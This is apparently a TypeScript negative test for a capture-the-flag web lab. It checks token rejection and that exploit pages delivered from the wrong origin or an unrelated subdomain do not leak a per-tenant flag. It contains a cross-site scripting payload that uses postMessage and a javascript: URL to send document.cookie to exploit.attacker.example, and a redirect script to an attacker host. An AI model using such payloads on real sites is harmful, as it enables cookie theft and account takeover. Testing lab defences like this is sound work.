import { assert, type Ctx } from '../../cli/harness.ts';
const deliver = async (c: Awaited<ReturnType<Ctx['enter']>>, page: string, url?: string) => {
  await c.post('/exploit-server', { html: page });
  return c.post('/exploit-server/deliver', url ? { url } : {});
};
const post =
  '<iframe src="https://app.northwind.example/dashboard" onload=\'this.contentWindow.postMessage({goto:"javascript:fetch(`https://exploit.attacker.example/c?`+document.cookie)"}, "*")\'></iframe>';
const relocate = (host: string) =>
  "<script>if(location.hostname!=='" +
  host +
  "'){location.href='https://" +
  host +
  "/exploit'}</script>";

export default async function negative(ctx: Ctx) {
  const anon = ctx.anon();
  assert((await anon.get('/workbench')).status === 401, 'anonymous request must be rejected');
  assert((await anon.get('/enter')).status === 401, '/enter without token');
  assert(
    (await anon.get('/enter?token=' + ctx.forgeToken('wrong-secret', 'u_x'))).status === 401,
    'forged token',
  );

  const c = await ctx.enter('u_normal');
  const clean = (r: { text: string }, what: string) =>
    assert(
      !r.text.includes(ctx.flag('u_normal')),
      what + ' must not reveal the flag: ' + r.text.slice(0, 600),
    );
  clean(await c.get('/workbench'), 'workbench');
  clean(await deliver(c, post), 'default exploit origin');
  clean(
    await deliver(
      c,
      relocate('www.attacker.example') +
        "<script>if(location.hostname.indexOf('www')===0){document.write(" +
        JSON.stringify(post) +
        ')}</script>',
    ),
    'unrelated subdomain',
  );
  assert(ctx.flag('u_normal') !== ctx.flag('u_other'), 'flags differ per tenant');
}
